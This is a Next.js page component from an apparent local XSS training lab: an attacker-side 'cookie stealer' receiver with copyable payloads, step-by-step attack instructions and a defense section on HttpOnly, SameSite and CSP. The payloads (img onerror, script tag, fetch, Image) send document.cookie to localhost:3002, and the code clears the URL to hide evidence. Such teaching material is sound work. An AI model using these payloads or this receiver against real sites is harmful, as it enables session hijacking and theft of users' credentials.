"use client";

import { useState, useEffect } from "react";
import Link from "next/link";

interface StolenCookie {
  timestamp: string;
  cookies: string;
  userAgent: string;
  referrer: string;
}

export default function CookieStealerPage() {
  const [stolenCookies, setStolenCookies] = useState<StolenCookie[]>([]);

  useEffect(() => {
    // Check URL for stolen cookie data
    if (typeof window !== "undefined") {
      const params = new URLSearchParams(window.location.search);
      const cookie = params.get("c");

      if (cookie) {
        const stolen: StolenCookie = {
          timestamp: new Date().toISOString(),
          cookies: decodeURIComponent(cookie),
          userAgent: navigator.userAgent,
          referrer: document.referrer || "direct",
        };

        setStolenCookies((prev) => [stolen, ...prev]);

        // In real attack, send to server
        console.log("🚨 COOKIES STOLEN:", stolen);

        // Clear URL to hide evidence
        window.history.replaceState({}, "", "/cookie-stealer");
      }
    }
  }, []);

  const xssPayload = `<img src="x" onerror="fetch('http://localhost:3002/cookie-stealer?c=' + encodeURIComponent(document.cookie))">`;

  const xssPayloadScript = `<script>fetch('http://localhost:3002/cookie-stealer?c=' + encodeURIComponent(document.cookie))</script>`;

  return (
    <div className="min-h-screen bg-black text-green-400 p-8 font-mono">
      <div className="max-w-6xl mx-auto">
        <Link href="/" className="text-blue-400 hover:underline mb-4 block">
          ← Back to Attacker Home
        </Link>

        <div className="border-2 border-red-500 p-6 rounded-lg bg-gray-900/50">
          <h1 className="text-3xl font-bold mb-4 text-red-500">
            🍪 Cookie Stealer / XSS Payload Receiver
          </h1>

          <div className="bg-yellow-900/30 border border-yellow-500 p-4 rounded mb-6">
            <h2 className="font-bold mb-2">Attack Scenario:</h2>
            <p className="text-sm">
              When XSS vulnerability exists on victim site, inject payload that
              sends cookies to this page. Session cookies → Session hijacking!
            </p>
          </div>

          <div className="grid md:grid-cols-2 gap-6 mb-6">
            {/* XSS Payloads */}
            <div className="bg-gray-800 p-4 rounded border border-red-500">
              <h3 className="font-bold mb-3 text-red-400">
                XSS Payloads (Copy & Inject):
              </h3>

              <div className="space-y-4">
                <div>
                  <p className="text-xs mb-2 text-gray-400">Image onerror:</p>
                  <div className="bg-black p-2 rounded text-xs overflow-x-auto">
                    <code>{xssPayload}</code>
                  </div>
                  <button
                    onClick={() => navigator.clipboard.writeText(xssPayload)}
                    className="mt-2 bg-red-600 hover:bg-red-700 px-3 py-1 rounded text-xs"
                  >
                    Copy Payload
                  </button>
                </div>

                <div>
                  <p className="text-xs mb-2 text-gray-400">Script tag:</p>
                  <div className="bg-black p-2 rounded text-xs overflow-x-auto">
                    <code>{xssPayloadScript}</code>
                  </div>
                  <button
                    onClick={() =>
                      navigator.clipboard.writeText(xssPayloadScript)
                    }
                    className="mt-2 bg-red-600 hover:bg-red-700 px-3 py-1 rounded text-xs"
                  >
                    Copy Payload
                  </button>
                </div>

                <div>
                  <p className="text-xs mb-2 text-gray-400">
                    Fetch API (modern):
                  </p>
                  <div className="bg-black p-2 rounded text-xs overflow-x-auto">
                    <code>
                      {`fetch('http://localhost:3002/cookie-stealer?c=' + document.cookie)`}
                    </code>
                  </div>
                </div>

                <div>
                  <p className="text-xs mb-2 text-gray-400">
                    Classic approach:
                  </p>
                  <div className="bg-black p-2 rounded text-xs overflow-x-auto">
                    <code>
                      {`new Image().src='http://localhost:3002/cookie-stealer?c=' + document.cookie`}
                    </code>
                  </div>
                </div>
              </div>
            </div>

            {/* Test Instructions */}
            <div className="bg-blue-900/30 border border-blue-500 p-4 rounded">
              <h3 className="font-bold mb-3 text-blue-400">
                🧪 Test This Attack:
              </h3>
              <ol className="space-y-2 text-sm list-decimal list-inside">
                <li>Go to XSS page on main site</li>
                <li>Copy one of the payloads from left</li>
                <li>Paste into vulnerable input field</li>
                <li>Submit the XSS payload</li>
                <li>Cookies will appear below ⬇️</li>
              </ol>

              <a
                href="http://localhost:3000/xss"
                target="_blank"
                rel="noopener noreferrer"
                className="mt-4 block bg-blue-600 hover:bg-blue-700 px-4 py-2 rounded text-center text-white"
              >
                Open Victim XSS Page
              </a>
            </div>
          </div>

          {/* Stolen Cookies Display */}
          <div className="bg-gray-800 p-4 rounded border border-green-500">
            <h3 className="font-bold mb-3 text-green-400">
              Stolen Cookies ({stolenCookies.length}):
            </h3>

            {stolenCookies.length === 0 ? (
              <div className="text-gray-500 text-sm text-center py-8">
                Waiting for XSS payload to execute...
                <br />
                No cookies stolen yet.
              </div>
            ) : (
              <div className="space-y-4">
                {stolenCookies.map((stolen, index) => (
                  <div
                    key={index}
                    className="bg-black p-4 rounded border border-red-500"
                  >
                    <div className="flex justify-between items-start mb-2">
                      <span className="text-red-400 font-bold">
                        Cookie Theft #{stolenCookies.length - index}
                      </span>
                      <span className="text-xs text-gray-500">
                        {new Date(stolen.timestamp).toLocaleString()}
                      </span>
                    </div>

                    <div className="space-y-2 text-xs">
                      <div>
                        <span className="text-gray-400">Cookies:</span>
                        <div className="bg-gray-900 p-2 rounded mt-1 text-green-400 break-all">
                          {stolen.cookies || "(no cookies)"}
                        </div>
                      </div>

                      <div>
                        <span className="text-gray-400">User Agent:</span>
                        <div className="bg-gray-900 p-2 rounded mt-1 break-all">
                          {stolen.userAgent}
                        </div>
                      </div>

                      <div>
                        <span className="text-gray-400">Referrer:</span>
                        <div className="bg-gray-900 p-2 rounded mt-1">
                          {stolen.referrer}
                        </div>
                      </div>
                    </div>
                  </div>
                ))}
              </div>
            )}
          </div>

          {/* Defense */}
          <div className="mt-6 bg-blue-900/30 border border-blue-500 p-4 rounded">
            <h3 className="font-bold mb-2 text-blue-400">🛡️ Defense:</h3>
            <ul className="list-disc list-inside space-y-1 text-sm">
              <li>
                <strong>Prevent XSS:</strong> Input sanitization, output
                encoding, CSP headers
              </li>
              <li>
                <strong>HttpOnly Cookies:</strong> Cannot be accessed by
                JavaScript
              </li>
              <li>
                <strong>Secure Cookie:</strong> Only sent over HTTPS
              </li>
              <li>
                <strong>SameSite Cookie:</strong> Prevent cross-site sending
              </li>
              <li>
                <strong>CSP:</strong> Content-Security-Policy prevents external
                requests
              </li>
            </ul>

            <div className="mt-3 bg-black p-3 rounded text-xs">
              <pre>
                {`// ✅ Secure cookie setting
Set-Cookie: session=abc123; 
  HttpOnly;           // JS cannot read
  Secure;             // HTTPS only  
  SameSite=Strict;    // No cross-site
  Path=/;
  Max-Age=3600`}
              </pre>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
